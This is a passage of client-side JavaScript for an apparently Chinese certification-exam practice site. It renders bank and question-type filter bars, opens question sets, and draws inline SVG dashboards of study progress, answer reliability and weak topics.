    return n.length > 16 ? n.slice(0, 15) + "…" : n;
  }

  /* 例内分库条：每库单独一个入口，题数直接摆出来，来源不再糊成一条 */
  function renderBankBar(ck) {
    var bar = document.getElementById("bankBar");
    if (!bar) return;
    if (!ck) { bar.hidden = true; bar.innerHTML = ""; return; }
    /* 简洁档：这套题只有一个分库时，「分库」整行没得选，直接不占地方 */
    if (SET.lean) {
      var live = 0;
      CASES[ck].banks.forEach(function (bk) { if (buildCaseItems(ck, bk).length) live++; });
      if (live <= 1) { bar.hidden = true; bar.innerHTML = ""; return; }
    }
    bar.hidden = false;
    var allItems = buildCaseItems(ck, "all"), total = allItems.length, exAll = 0;
    allItems.forEach(function (x) { if (x.ex && x.ex.w) exAll++; });
    var html = '<span class="bklab">分库</span>' +
      '<button class="bkchip' + (S.sub === "all" ? " on" : "") + ' mix" data-sub="all">' +
      '全部<b>' + total + '</b>' + (exAll ? '<i class="bkex">精' + exAll + '</i>' : '') + '</button>';
    CASES[ck].banks.forEach(function (bk) {
      var list = buildCaseItems(ck, bk), n = list.length;
      if (!n) return;
      var ex = 0;
      list.forEach(function (x) { if (x.ex && x.ex.w) ex++; });
      html += '<button class="bkchip' + (S.sub === bk ? " on" : "") + '" data-sub="' + esc(bk) + '"' +
        ' title="' + esc(shortBankName(bk) + '：' + n + ' 题，其中 ' + ex + ' 题有逐题精讲解析') + '">' +
        esc(shortBankName(bk)) + '<b>' + n + '</b>' + (ex ? '<i class="bkex">精' + ex + '</i>' : '') + '</button>';
    });
    bar.innerHTML = html;
  }

  function switchSub(bk) {
    var ck = (S.bank.indexOf("case:") === 0) ? S.bank.slice(5) : null;
    if (!ck) return;
    S.sub = bk;
    S.items = typeScopeItems();
    S.i = 0; S.ghosted = false; S.selfJudge = null;
    clearNextTimer();
    var jb = document.getElementById("judgeBox"); if (jb) { jb.hidden = true; jb.className = "judgebox"; }
    renderBankBar(ck);
    renderTypeBar();
    var title = document.getElementById("stageBank");
    /* 库名已经含在例名里（HCIA-AI / 网络赛道）就别再拼一遍，标题不重复 */
    var shortn = bk === "all" ? "" : shortBankName(bk);
    var core = shortn.replace(/题库$/, "");
    if (core && CASES[ck].name.indexOf(core) > -1) shortn = "";
    if (title) title.textContent = CASES[ck].name + (shortn ? " · " + shortn : "") +
      (S.type === "all" ? "" : " · " + (TYPE[S.type] || "") + "专练");
    renderAll();
    /* 停在统计页时切库，看板必须立刻跟着切，不能还挂着整例的数 */
    var stg = document.getElementById("stage");
    if (stg && stg.getAttribute("data-ctab") === "stat") renderCaseStats(ck, S.sub);
  }

  /* ---------- 题型：先分好类，再按题型单独抽成一套 ----------
     scope 是"当前库 + 当前模式"的全部题（不受题型影响），题型条与统计都从它算，
     这样题型数量始终是全量口径，不会被上一次的筛选越筛越少。 */
  var TYPE_ORDER = ["s", "m", "j", "f"];
  function typeScopeItems(raw) {
    if ((S.bank || "").indexOf("case:") === 0) {
      var ck = S.bank.slice(5);
      var arr = buildCaseItems(ck, S.sub);
      if (!raw && S.type && S.type !== "all") {
        arr = arr.filter(function (q) { return q.t === S.type; });
      }
      /* 例里也要吃这四种模式，否则「随机 / 错题 / 到期复测 / 细节易错」点了等于没点 */
      arr = filterByMode(arr, S.mode);
      if (S.mode === "rand") arr = shuffleBy(arr, "case:" + ck + ":" + S.sub + ":" + S.salt);
      return arr;
    }
    return buildItems(S.bank, S.mode, raw);
  }

  function typeCounts() {
    var pool = typeScopeItems(true), cnt = { s: 0, m: 0, j: 0, f: 0 };
    pool.forEach(function (q) { if (cnt[q.t] !== undefined) cnt[q.t]++; });
    return { total: pool.length, cnt: cnt };
  }

  function renderTypeBar() {
    var bar = document.getElementById("typeBar");
    if (!bar) return;
    var st = typeCounts(), cnt = st.cnt;
    if (!st.total) { bar.hidden = true; bar.innerHTML = ""; return; }
    var html = '<span class="bklab">题型</span>' +
      '<button class="bkchip' + (!S.type || S.type === "all" ? " on" : "") + '" data-qt="all" ' +
      'title="不按题型切，整卷混着做">全部<b>' + st.total + '</b></button>';
    TYPE_ORDER.forEach(function (t) {
      if (!cnt[t]) return;
      html += '<button class="bkchip' + (S.type === t ? " on" : "") + '" data-qt="' + t + '" ' +
        'title="' + (TYPE[t] || t) + '专练：只抽这一种题型，成一套连着做">' +
        (TYPE[t] || t) + '<b>' + cnt[t] + '</b></button>';
    });
    bar.hidden = false;
    bar.innerHTML = html;
  }

  function applyType(t) {
    S.type = t || "all";
    markTypes();
    S.items = typeScopeItems();
    S.i = 0; S.ghosted = false; S.selfJudge = null;
    clearNextTimer();
    var jb = document.getElementById("judgeBox"); if (jb) { jb.hidden = true; jb.className = "judgebox"; }
    renderTypeBar();
    /* 标题跟着题型走：切到哪种就把后缀换成哪种，回「全部」就去掉后缀 */
    var hd = document.getElementById("stageBank");
    if (hd) {
      hd.textContent = hd.textContent.replace(/ · (单选|多选|判断|填空)专练$/, "") +
        (S.type === "all" ? "" : " · " + (TYPE[S.type] || "") + "专练");
    }
    if (S.items.length) {
      renderAll();
      flashNav((S.type === "all" ? "全部题型" : (TYPE[S.type] || S.type) + "专练") + " · 共 " + S.items.length + " 题");
    } else {
      renderAll();
      flashNav("这个范围里没有" + (TYPE[S.type] || "") + "题");
    }
  }

  function openCase(ck, type) {
    /* 整例要这一例下所有库的题：先去取，取完再开 */
    withBanks("case:" + ck, "这一例的题", function () { openCaseNow(ck, type); });
  }
  function openCaseNow(ck, type) {
    var st = document.getElementById("stage");
    if (!st || !CASES[ck]) return;
    S.bank = "case:" + ck; S.sub = "all"; S.mode = "seq"; S.i = 0; S.ghosted = false;
    S.salt = (S.salt || 1) + 1; S.optPerm = {};
    S.recite = false; S.qa = false; S.selfJudge = null;
    S.type = (type && TYPE[type]) ? type : "all"; markTypes(); clearNextTimer();
    S.items = typeScopeItems();
    /* 每进一套题就记一条场次，便于事后精确删 */
    S.histId = pushHist({
      bank: "case:" + ck, mode: "seq", type: S.type,
      title: CASES[ck].name + (S.type === "all" ? "" : " · " + TYPE[S.type]),
      total: S.items.length
    });
    st.hidden = false;
    document.body.style.overflow = "hidden";
    document.getElementById("stageBank").textContent = CASES[ck].name + (S.type === "all" ? "" : " · " + TYPE[S.type] + "专练");
    var jb = document.getElementById("judgeBox"); if (jb) { jb.hidden = true; jb.className = "judgebox"; }
    switchCaseTab("drill");
    renderBankBar(ck);
    renderTypeBar();
    renderAll();
    renderCaseResources(ck);
    renderCaseStats(ck);
  }

  /* 每库独立网址的落点：/b/<库>/ 带 __LD_ENTRY__，主站也吃 ?bank=<库>。
     打开就停在那一库的做题页，不用先过首页。 */
  function openBankKey(key) {
    if (!key) return false;
    if (key === "all") return false;
    var ck = null;
    for (var c in CASES) {
      if (CASES[c] && (CASES[c].banks || []).indexOf(key) > -1) { ck = c; break; }
    }
    if (!ck) {
      /* 兜底：库里认这个键、但没有归属例（新导入的库），就地补一例再进 */
      var b0 = bankList().filter(function (x) { return x.key === key; })[0];
      if (b0) {
        var c0 = caseOf(b0);
        if (!CASES[c0]) CASES[c0] = { name: c0 === "E" ? "我的上传" : "附加库", sub: "", banks: [], tracks: ["general"] };
        if (CASES[c0].banks.indexOf(key) < 0) CASES[c0].banks.push(key);
        ck = c0;
      }
    }
    if (!ck) { flashNav("没有这个库：" + key); return false; }
    withBanks(key, shortBankName(key) + " 的题", function () {
      openCaseNow(ck);
      switchSub(key);
      flashNav("已打开 " + shortBankName(key));
    });
    return true;
  }
  window.__LD_OPEN_BANK = openBankKey;

  function switchCaseTab(tab) {
    var st = document.getElementById("stage");
    st.setAttribute("data-ctab", tab);
    document.querySelectorAll("#caseTabs .ctab").forEach(function (b) {
      b.classList.toggle("on", b.getAttribute("data-ctab") === tab);
    });
    // 统计页每次都重算：答完题切回来看的必须是最新数字
    if (tab === "stat") {
      var ck = (S.bank || "").indexOf("case:") === 0 ? S.bank.slice(5) : null;
      if (ck) renderCaseStats(ck);
    }
  }

  var CASE_ORDER = {A: 1, B: 2, C: 3, D: 4, E: 5, F: 6, G: 7};
  function renderCaseEntries() {
    var el = document.getElementById("caseEntries");
    if (!el) return;
    el.innerHTML = Object.keys(CASES).map(function (ck) {
      var meta = CASES[ck];
      var caseN = (((STATS || {}).cases || {})[ck]) || 0;
      var bkStat = DATA.banks || {};
      /* 题型分布：只看这一例各库的 s/m/j/f 合计（构建期已算好） */
      var tc = { s: 0, m: 0, j: 0, f: 0 };
      meta.banks.forEach(function (bk) {
        var m = bkStat[bk];
        if (!m) return;
        tc.s += m.s || 0; tc.m += m.m || 0; tc.j += m.j || 0; tc.f += m.f || 0;
      });
      return '<div class="case-card">' +
        '<div class="cc-no">0' + CASE_ORDER[ck] + ' / CASE</div>' +
        '<div class="cc-name">' + esc(meta.name) + '</div>' +
        '<div class="cc-sub">' + esc(meta.sub) + '</div>' +
        '<div class="cc-banks">' + meta.banks.map(function (bk) {
          var n = (bkStat[bk] || {}).n || 0;
          if (!n) return '';
          var sm = setMeta(bk);
          return '<button class="ccbk" data-case="' + ck + '" data-case-bank="' + esc(bk) + '"' +
            (sm ? ' title="' + esc(sm.source + " · 上传于 " + sm.uploaded + " · 点开看这一套的看板") + '"' : ' title="点开看这一套的看板"') + '>' +
            esc(shortBankName(bk)) + (sm ? '<i class="ccdate">' + esc(sm.uploaded.slice(5)) + '</i>' : '') +
            '<b>' + n + '</b></button>';
        }).join("") + '</div>' +
        '<div class="cc-types">' + (function () {
          var out = TYPE_ORDER.filter(function (t) { return tc[t] > 0; }).map(function (t) {
            return '<button class="ctype" data-case-type="' + ck + ':' + t + '" ' +
              'title="只做本例的' + TYPE[t] + '题，单独成一套">' + TYPE[t] + '<b>' + tc[t] + '</b></button>';
          }).join("");
          return out ? '<span class="ctl">题型专练</span>' + out : "";
        })() + '</div>' +
        '<div class="cc-meta"><b>' + caseN + '</b><span>题 · ' +
        (ck === "E" ? SETS.length + ' 套，按套单独进' : meta.banks.length + ' 库，分库进') + '</span></div>' +
        '<button class="cc-go" data-case="' + ck + '">进入</button></div>';
    }).join("");
  }

  var RES_KIND = {link: "链接", lab: "实验手册", doc: "文档", img: "图片题库"};
  function renderCaseResources(ck) {
    var panel = document.getElementById("caseResPanel");
    var items = ((DATA.resources || {}).items || []).filter(function (r) {
      return CASES[ck].tracks.indexOf(r.track) > -1;
    });
    panel.innerHTML = '<h3>' + esc(CASES[ck].name) + ' · 资源（' + items.length + '）</h3>' +
      '<div class="cc-resgrid">' + items.map(function (r) {
        var link = r.url ? '<a href="' + esc(r.url) + '" target="_blank" rel="noopener noreferrer">' +
          esc(r.url) + '</a>' : '';
        return '<div class="cc-resitem"><div class="k">' + (RES_KIND[r.kind] || r.kind) +
          ' · ' + esc(r.track) + '</div><div class="t">' + esc(r.title) + '</div>' +
          (r.desc ? '<div class="d">' + esc(r.desc) + '</div>' : '') + link + '</div>';
      }).join("") + '</div>';
  }

  /* ---------- 图表：纯内联 SVG，无依赖、离线可看 ---------- */
  var CH = ["#0E5A46", "#3F7D64", "#6E9C84", "#A6C1B2", "#C9A227", "#B4593F", "#5B6B8C", "#8A6FA8"];
  function pctOf(a, b) { return b ? Math.round(a / b * 100) : 0; }
  function shortLab(s, n) { s = String(s || "未归类"); return s.length > (n || 12) ? s.slice(0, n || 12) + "…" : s; }

  function chartCard(title, sub, svg, foot) {
    return '<div class="cc-chart"><div class="cc-ch-head"><b>' + esc(title) + '</b>' +
      (sub ? '<span>' + esc(sub) + '</span>' : '') + '</div>' + svg +
      (foot ? '<div class="cc-ch-foot">' + foot + '</div>' : '') + '</div>';
  }

  function svgDonut(parts, centerLab, centerSub) {
    var cx = 88, cy = 88, r = 58, sw = 20, C = 2 * Math.PI * r, tot = 0, off = 0;
    parts.forEach(function (p) { tot += p.v; });
    var seg = "";
    parts.forEach(function (p, k) {
      if (!p.v) return;
      var len = tot ? p.v / tot * C : 0;
      seg += '<circle cx="' + cx + '" cy="' + cy + '" r="' + r + '" fill="none" stroke="' + (p.c || CH[k % CH.length]) +
        '" stroke-width="' + sw + '" stroke-dasharray="' + Math.max(0, len - 1.4).toFixed(2) + ' ' + (C - len + 1.4).toFixed(2) +
        '" stroke-dashoffset="' + (-off).toFixed(2) + '" transform="rotate(-90 ' + cx + ' ' + cy + ')"/>';
      off += len;
    });
    var leg = parts.map(function (p, k) {
      return '<g transform="translate(178,' + (30 + k * 23) + ')">' +
        '<rect width="8" height="8" rx="2" fill="' + (p.c || CH[k % CH.length]) + '"/>' +
        '<text x="14" y="8" font-size="11.5" fill="var(--sub)">' + esc(p.lab) + '</text>' +
        '<text x="196" y="8" font-size="11.5" fill="var(--ink)" text-anchor="end">' + p.v + '</text>' +
        '<text x="240" y="8" font-size="10.5" fill="var(--mute)" text-anchor="end">' + pctOf(p.v, tot) + '%</text></g>';
    }).join("");
    return '<svg viewBox="0 0 430 176" class="chart-svg" role="img">' + seg +
      '<text x="' + cx + '" y="' + (cy - 1) + '" text-anchor="middle" font-size="24" font-weight="700" fill="var(--ink)">' + esc(String(centerLab)) + '</text>' +
      '<text x="' + cx + '" y="' + (cy + 17) + '" text-anchor="middle" font-size="10.5" fill="var(--mute)">' + esc(centerSub || "题") + '</text>' +
      leg + '</svg>';
  }

  function svgHBars(rows, unit, emptyMsg) {
    if (!rows.length) return '<div class="cc-ch-empty">' + esc(emptyMsg || "暂无数据") + '</div>';
    var W = 430, labW = 132, barX = labW + 6, barW = W - barX - 44, rowH = 25, H = rows.length * rowH + 10, max = 1;
    rows.forEach(function (r) { if (r.v > max) max = r.v; });
    return '<svg viewBox="0 0 ' + W + ' ' + H + '" class="chart-svg" role="img">' + rows.map(function (r, i) {
      var y = 6 + i * rowH, w = Math.max(2, r.v / max * barW), c = r.c || CH[i % CH.length];
      return '<text x="0" y="' + (y + 12) + '" font-size="11.5" fill="var(--sub)">' + esc(shortLab(r.lab, 12)) + '</text>' +
        '<rect x="' + barX + '" y="' + (y + 3) + '" width="' + barW + '" height="11" rx="3" fill="#EDF1EE"/>' +
        '<rect x="' + barX + '" y="' + (y + 3) + '" width="' + w.toFixed(1) + '" height="11" rx="3" fill="' + c + '"/>' +
        '<text x="' + (W - 2) + '" y="' + (y + 12) + '" font-size="11.5" text-anchor="end" fill="var(--ink)">' + r.v + (unit || "") + '</text>';
    }).join("") + '</svg>';
  }

  function svgStack(parts) {
    var W = 430, tot = 0, x = 0;
    parts.forEach(function (p) { tot += p.v; });
    tot = tot || 1;
    var seg = parts.map(function (p, k) {
      var w = p.v / tot * W, s = "";
      if (p.v) s = '<rect x="' + x.toFixed(1) + '" y="8" width="' + Math.max(0, w - 1.6).toFixed(1) + '" height="18" rx="3" fill="' + CH[k % CH.length] + '"/>';
      x += w; return s;
    }).join("");
    var leg = parts.map(function (p, k) {
      return '<span class="cc-lg"><i style="background:' + CH[k % CH.length] + '"></i>' + esc(p.lab) + ' <b>' + p.v + '</b></span>';
    }).join("");
    return '<svg viewBox="0 0 430 34" class="chart-svg chart-stack" role="img">' + seg + '</svg><div class="cc-legend">' + leg + '</div>';
  }

  function svgDays(map, days) {
    var W = 430, H = 132, padB = 22, n = days.length, gap = 5, bw = (W - 32) / n - gap, max = 1;
    days.forEach(function (d) { max = Math.max(max, (map[d.k] || {}).n || 0); });
    var bars = days.map(function (d, i) {
      var o = map[d.k] || { n: 0, ok: 0 }, x = 8 + i * (bw + gap), hAll = (H - padB - 12) * (o.n / max);
      var hOk = o.n ? hAll * (o.ok / o.n) : 0;
      var body = '<rect x="' + x.toFixed(1) + '" y="' + (H - padB - hAll).toFixed(1) + '" width="' + bw.toFixed(1) + '" height="' + hAll.toFixed(1) + '" rx="2" fill="' + CH[3] + '"/>';
      if (hAll > 0.5) body += '<rect x="' + x.toFixed(1) + '" y="' + (H - padB - hOk).toFixed(1) + '" width="' + bw.toFixed(1) + '" height="' + hOk.toFixed(1) + '" rx="2" fill="' + CH[0] + '"/>';
      var lab = (i % 3 === 0 || i === n - 1) ? '<text x="' + (x + bw / 2).toFixed(1) + '" y="' + (H - 6) + '" font-size="9.5" text-anchor="middle" fill="var(--mute)">' + esc(d.m + "/" + d.d) + '</text>' : "";
      return body + lab;
    }).join("");
    return '<svg viewBox="0 0 430 ' + H + '" class="chart-svg" role="img">' +
      '<line x1="8" y1="' + (H - padB) + '" x2="' + (W - 10) + '" y2="' + (H - padB) + '" stroke="#E3E9E5"/>' + bars + '</svg>' +
      '<div class="cc-legend"><span class="cc-lg"><i style="background:' + CH[3] + '"></i>答题量 <b>' + max + ' 峰值</b></span>' +
      '<span class="cc-lg"><i style="background:' + CH[0] + '"></i>答对 <b>深色段</b></span></div>';
  }

  function dayKeys(n) {
    var out = [], now = new Date();
    for (var i = n - 1; i >= 0; i--) {
      var d = new Date(now.getFullYear(), now.getMonth(), now.getDate() - i);
      out.push({ k: d.getFullYear() + "-" + ("0" + (d.getMonth() + 1)).slice(-2) + "-" + ("0" + d.getDate()).slice(-2), m: d.getMonth() + 1, d: d.getDate() });
    }
    return out;
  }

  /* 看板范围：整例（all）或某一库 / 某一套（库 key）。
     以前这个函数只认 example，切了分库条看板还是整例的数——这就是「分割不清」的根子。 */
  function statScopeOf(ck, sub) {
    var sc = sub == null ? (S.sub || "all") : sub;
    return (sc && sc !== "all") ? sc : "all";
  }

  function renderCaseStats(ck, sub) {
    var panel = document.getElementById("caseStatPanel"), v = DATA.verify || {};
    /* 看板是逐题算的，这一例的题还没到手就先取，取完再算，别拿空数组糊一个全 0 的板 */
    if (!LQ.total) {
      var needS = banksOfCase(ck);
      var missing = needS.filter(function (k) { return !LQ.ok[k]; });
      if (missing.length) {
        if (panel) panel.innerHTML = '<div class="empty">正在取这一例的题，取完自动出板…</div>';
        ensureBanks(needS).then(function () { renderCaseStats(ck, sub); });
        return;
      }
    }
    var sc = statScopeOf(ck, sub);
    var items = buildCaseItems(ck, sc === "all" ? null : sc);
    var c2 = 0, rv = 0, db = 0, src = 0, ans = 0, pf = 0, pw = 0, doc = 0, withEx = 0;
    var typeC = { s: 0, m: 0, j: 0, f: 0 }, topicC = {}, bankC = {}, done = 0, right = 0, due = 0, topicStat = {};
    var wrongN = 0, triesN = 0, xvC = {}, xvConflict = [];
    var now = Date.now();
    items.forEach(function (q) {
      if (q.platform && q.platform.verdict === "right") { pf++; ans++; }
      else if (q.platform && q.platform.verdict === "wrong") {
        if (q.docVerify) { doc++; ans++; pw++; }
        else if ((q.platform.official || []).length) { rv++; ans++; } else { pw++; db++; }
      } else {
        if (v.consistent && v.consistent[q.id]) c2++;
        else if (v.reviewed && v.reviewed[q.id]) rv++;
        else if (v.doubt && v.doubt[q.id]) db++;
        else src++;
        if (!noKey(q)) ans++;
      }
      if (q.ex && q.ex.w) withEx++;
      typeC[q.t || "s"] = (typeC[q.t || "s"] || 0) + 1;
      topicC[q.topic || "未归类"] = (topicC[q.topic || "未归类"] || 0) + 1;
      var bn = shortBankName(q.b) || q.bn || "未分库";
      bankC[bn] = (bankC[bn] || 0) + 1;
      var rec = store.ans[q.id];
      if (rec) { done++; if (rec.ok) right++; }
      if (q.id && store.wrong.indexOf(q.id) > -1) wrongN++;
      var tr = (store.tries || {})[q.id];
      if (tr && tr.n) triesN += tr.n;
      if (q.xv && q.xv.state) {
        xvC[q.xv.state] = (xvC[q.xv.state] || 0) + 1;
        if (q.xv.state === "冲突") xvConflict.push(q.no);
      }
      var tp = q.topic || "未归类", ts = topicStat[tp] || (topicStat[tp] = { n: 0, ok: 0 });
      if (rec) { ts.n++; if (rec.ok) ts.ok++; }
      var sch = store.sched[q.id];
      if (sch && sch.s > 0 && sch.s < 4 && sch.next && sch.next <= now) due++;
    });
    var donut = svgDonut([
      { lab: "单选", v: typeC.s || 0 }, { lab: "多选", v: typeC.m || 0 },
      { lab: "判断", v: typeC.j || 0 }, { lab: "填空", v: typeC.f || 0 }
    ], items.length, "题");
    var topics = Object.keys(topicC).map(function (k) { return { lab: k, v: topicC[k] }; })
      .sort(function (a, b) { return b.v - a.v; }).slice(0, 8);
    var banks = Object.keys(bankC).map(function (k, i) { return { lab: k, v: bankC[k], c: CH[i % CH.length] }; })
      .sort(function (a, b) { return b.v - a.v; }).slice(0, 8);
    var conf = svgStack([
      { lab: "平台判对", v: pf }, { lab: "判错已核定", v: pw }, { lab: "多源一致", v: c2 },
      { lab: "复核一致", v: rv }, { lab: "原卷", v: src }
    ]);
    var logs = store.log || {};
    var daily = svgDays(logs, dayKeys(14));
    var resItems = ((DATA.resources || {}).items || []).filter(function (r) { return CASES[ck].tracks.indexOf(r.track) > -1; });
    var resKind = {}, RES = { link: "链接", lab: "实验手册", doc: "文档", img: "图片题库" };
    resItems.forEach(function (r) { var k = RES[r.kind] || r.kind; resKind[k] = (resKind[k] || 0) + 1; });
    var resBars = svgHBars(Object.keys(resKind).map(function (k) { return { lab: k, v: resKind[k] }; }), " 份");
    var weak = Object.keys(topicStat).filter(function (k) { return topicStat[k].n >= 3; })
      .map(function (k) {
        var o = topicStat[k], errRate = 1 - o.ok / o.n;
        return { lab: k, v: Math.round(errRate * 100), n: o.n, c: errRate >= 0.5 ? CH[5] : (errRate > 0 ? CH[4] : CH[2]) };
      }).sort(function (a, b) { return b.v - a.v || b.n - a.n; }).slice(0, 6);
    var weakBars = svgHBars(weak.map(function (w) { return { lab: w.lab, v: w.v, c: w.c }; }), "%",
      done ? "样本还不够：同一知识点答满 3 题才统计" : "本例题库还没开练");

    var kpi = function (t, val, sub) {
      return '<div class="cc-kpi"><div class="t">' + t + '</div><div class="v">' + val + '</div>' +
        (sub ? '<div class="s">' + sub + '</div>' : '') + '</div>';
    };
    /* 范围切换条：整例 / 每个库或每个套，一眼看出每题组的体量和已答情况 */
    var scopeBtns = '<button class="chip' + (sc === "all" ? " on" : "") + '" data-cstat-lib="all">' +
      '整例<b>' + buildCaseItems(ck).length + '</b></button>';
    CASES[ck].banks.forEach(function (bk) {
      var n = buildCaseItems(ck, bk).length;
      if (!n) return;
      var d0 = 0;
      buildCaseItems(ck, bk).forEach(function (q) { if (store.ans[q.id]) d0++; });
      scopeBtns += '<button class="chip' + (sc === bk ? " on" : "") + '" data-cstat-lib="' + esc(bk) + '" ' +
        'title="只看这一套：' + n + ' 题，已答 ' + d0 + '">' +
        esc(shortBankName(bk)) + '<b>' + n + '</b>' + (d0 ? '<i class="bkex">答' + d0 + '</i>' : '') + '</button>';
    });

    /* 分库一览：一行一套，点行即切范围；这是「单看一套总数据」的入口 */
    var libRows = "";
    if (CASES[ck].banks.length > 1) {
      libRows = '<div class="cc-chart cstat-libs"><div class="cc-ch-head"><b>各套 / 各库一览</b>' +
        '<span>点一行就把看板切到那一套</span></div><table class="cc-libtab"><thead><tr>' +
        '<th>范围</th><th>题量</th><th>带答案</th><th>有解析</th><th>已答</th><th>正确率</th><th>错题</th><th></th>' +
        '</tr></thead><tbody>';
      CASES[ck].banks.forEach(function (bk) {
        var its = buildCaseItems(ck, bk), n = its.length;
        if (!n) return;
        var dn = 0, rt = 0, exN = 0, anN = 0, wn = 0;
        its.forEach(function (q) {
          var r = store.ans[q.id];
          if (r) { dn++; if (r.ok) rt++; }
          if (store.wrong.indexOf(q.id) > -1) wn++;
          if (q.ex && q.ex.w) exN++;
          if (!noKey(q)) anN++;
        });
        libRows += '<tr data-cstat-lib="' + esc(bk) + '"' + (sc === bk ? ' class="on"' : '') + '>' +
          '<td>' + esc(shortBankName(bk)) + '</td>' +
          '<td class="n">' + n + '</td><td class="n">' + anN + '</td><td class="n">' + exN + '</td>' +
          '<td class="n">' + dn + '</td><td class="n">' + (dn ? pctOf(rt, dn) + "%" : "—") + '</td>' +
          '<td class="n">' + wn + '</td>' +
          '<td><button class="linkbtn" data-cstat-lib="' + esc(bk) + '">看这套</button></td></tr>';
      });
      libRows += '</tbody></table></div>';
    }

    /* 双版对照：同一道题在本套与既有库里答案不一致的，单列一张卡，不埋在备注里 */
    var xvKeys = Object.keys(xvC);
    var xvCard = "";
    if (xvKeys.length) {
      var XVORDER = ["一致", "互补", "反义", "冲突", "待核"];
      var xvBars = '<div class="cc-legend cstat-xv">' + XVORDER.filter(function (k) { return xvC[k]; })
        .map(function (k) {
          var c = k === "冲突" ? CH[5] : (k === "反义" ? CH[4] : (k === "一致" ? CH[0] : CH[2]));
          return '<span class="cc-lg"><i style="background:' + c + '"></i>' + esc(k) + ' <b>' + xvC[k] + '</b></span>';
        }).join("") + '</div>' +
        (xvConflict.length ? '<div class="cstat-xvlist">需人工定夺：' + xvConflict.map(function (n) {
          return '<button class="linkbtn" data-cstat-q="' + n + '">第 ' + n + ' 题</button>';
        }).join("") + '</div>' : '<div class="cc-ch-empty">没有硬冲突</div>');
      xvCard = chartCard("与本例既有库的对照", xvKeys.reduce(function (a, k) { return a + xvC[k]; }, 0) + " 题已比对",
        xvBars, "「冲突」= 两份转录答案相反，站内先按既有核定，冲突留给人工定夺");
    }

    var scopeName = sc === "all" ? "整例" : shortBankName(sc);
    panel.innerHTML = '<h3>' + esc(CASES[ck].name) + ' · 数据看板' +
      '<span class="cstat-scope-lab">' + esc(scopeName) + ' · ' + items.length + ' 题</span></h3>' +
      '<div class="cstat-scope">' + scopeBtns + '</div>' +
      '<div class="cc-kpis">' +
        kpi("范围题量", items.length, meta_note(ck) + " · " + scopeName) +
        kpi("带答案", ans, pctOf(ans, items.length) + "% 覆盖") +
        kpi("有解析", withEx, pctOf(withEx, items.length) + "% 覆盖") +
        kpi("我已答", done, pctOf(done, items.length) + "% 过一遍") +
        kpi("正确率", done ? pctOf(right, done) + "%" : "—", done ? right + " / " + done : "还没开始") +
        kpi("错题 / 待复习", wrongN + " / " + due, wrongN ? "错题优先，到期次之" : (due ? "到期的先扫" : "干净")) +
      '</div>' +
      '<div class="cstat-acts">' +
        '<button class="btn-main" data-cstat-go="tts">听这一范围</button>' +
        '<button class="btn-line" data-cstat-go="drill">从第一题做</button>' +
        '<button class="btn-line" data-cstat-go="undo">只做未做</button>' +
        '<span class="cap">' + (triesN ? "这些题累计作答 " + triesN + " 次" : "还没有作答记录") + '</span>' +
      '</div>' +
      '<div class="cc-chartgrid">' +
        chartCard("题型分布", "本范围 " + items.length + " 题", donut, "单选" + (typeC.s || 0) + " · 多选" + (typeC.m || 0) + " · 判断" + (typeC.j || 0) + " · 填空" + (typeC.f || 0)) +
        chartCard("答案可信度构成", "按来源分档", conf, "「原卷」= 答案随题给出、未独立核验；「复核/一致」= 至少两处对得上") +
        chartCard("知识点分布 Top 8", "该背的密度", svgHBars(topics, " 题"), topics.length ? "最长的那条就是最该先扫的" : "") +
        chartCard("分库题量", "按库分开练", svgHBars(banks, " 题"), banks.length > 1 ? "点上方「分库」或看板里的行，可单独练一套" : "") +
        chartCard("近 14 天答题", "本机记录 · 深色为答对", daily, "空的格子就是没练的日子") +
        chartCard("配套资料", resItems.length + " 份", resBars, resItems.length ? "在「资源」页签里打开" : "本例暂无配套资料") +
        chartCard("薄弱知识点", done ? "按错误率排 · 样本≥3 题" : "做几题后就有", weakBars,
          done ? "红色=错一半以上，黄色=有错，绿色=全对" : "本范围还没开练，先去做题") +
        xvCard +
      '</div>' + libRows;
    if (ck === "B") panel.insertAdjacentHTML("beforeend", examRunsHtml());
  }

  function meta_note(ck) {
    var m = (CASES[ck] || {});
    if (ck === "E") return SETS.length + " 套上传";
    return m.banks ? m.banks.length + " 库" : "";
  }

  /* ---------- 首页：全局数据看板 ---------- */
  function svgProg(rows) {
    var W = 430, labW = 138, barX = labW + 6, barW = W - barX - 78, rowH = 27, H = rows.length * rowH + 8;
    return '<svg viewBox="0 0 ' + W + ' ' + H + '" class="chart-svg" role="img">' + rows.map(function (r, i) {
      var y = 4 + i * rowH, p = r.total ? Math.min(1, r.done / r.total) : 0;
      return '<text x="0" y="' + (y + 13) + '" font-size="11.5" fill="var(--sub)">' + esc(shortLab(r.lab, 14)) + '</text>' +
        '<rect x="' + barX + '" y="' + (y + 4) + '" width="' + barW + '" height="12" rx="3" fill="#EDF1EE"/>' +
        '<rect x="' + barX + '" y="' + (y + 4) + '" width="' + (barW * p).toFixed(1) + '" height="12" rx="3" fill="' + CH[i % CH.length] + '"/>' +
        '<text x="' + (W - 2) + '" y="' + (y + 14) + '" font-size="11" text-anchor="end" fill="var(--ink)">' +
        pctOf(r.done, r.total) + '% <tspan fill="var(--mute)">' + r.done + "/" + r.total + '</tspan></text>';
    }).join("") + '</svg>';
  }

  function streakDays(log) {
    var n = 0, d = new Date();
    for (;;) {
      var k = d.getFullYear() + "-" + ("0" + (d.getMonth() + 1)).slice(-2) + "-" + ("0" + d.getDate()).slice(-2);
      if ((log[k] || {}).n) { n++; d = new Date(d.getFullYear(), d.getMonth(), d.getDate() - 1); }
      else break;
    }
    return n;
  }

  function renderHomeDash() {
    var host = document.getElementById("homeDash");
    if (!host) return;
    /* 首页看板走构建期算好的统计：不再为了几个数字把全库题先拉一遍 */
    var ST = STATS || {};
    var totalAll = ST.total || (DATA.count || 0);
    if (!totalAll) return;
    var log = store.log || {}, cases = ["A", "B", "C", "D"];
    var done = 0, right = 0;
    for (var _id in store.ans) {
      if (!Object.prototype.hasOwnProperty.call(store.ans, _id)) continue;
      done++;
      if (store.ans[_id] && store.ans[_id].ok) right++;
    }
    var ex = ST.ex || 0;
    var per = [], idBank = {}, wrongBank = {};
    var idCase = function (id) {
      var r = DATA.idr || [], n = +id;
      for (var i = 0; i < r.length; i++) if (n >= r[i][1] && n <= r[i][2]) {
        var bb = (DATA.banks || {})[r[i][0]];
        return (bb && bb.case) || "A";
      }
      return "?";
    };
    cases.forEach(function (ck) {
      per.push({ lab: (CASES[ck] || {}).name || ck, done: 0, total: (ST.cases || {})[ck] || 0 });
    });
    store.wrong.forEach(function (id) {
      var ck = idCase(id);
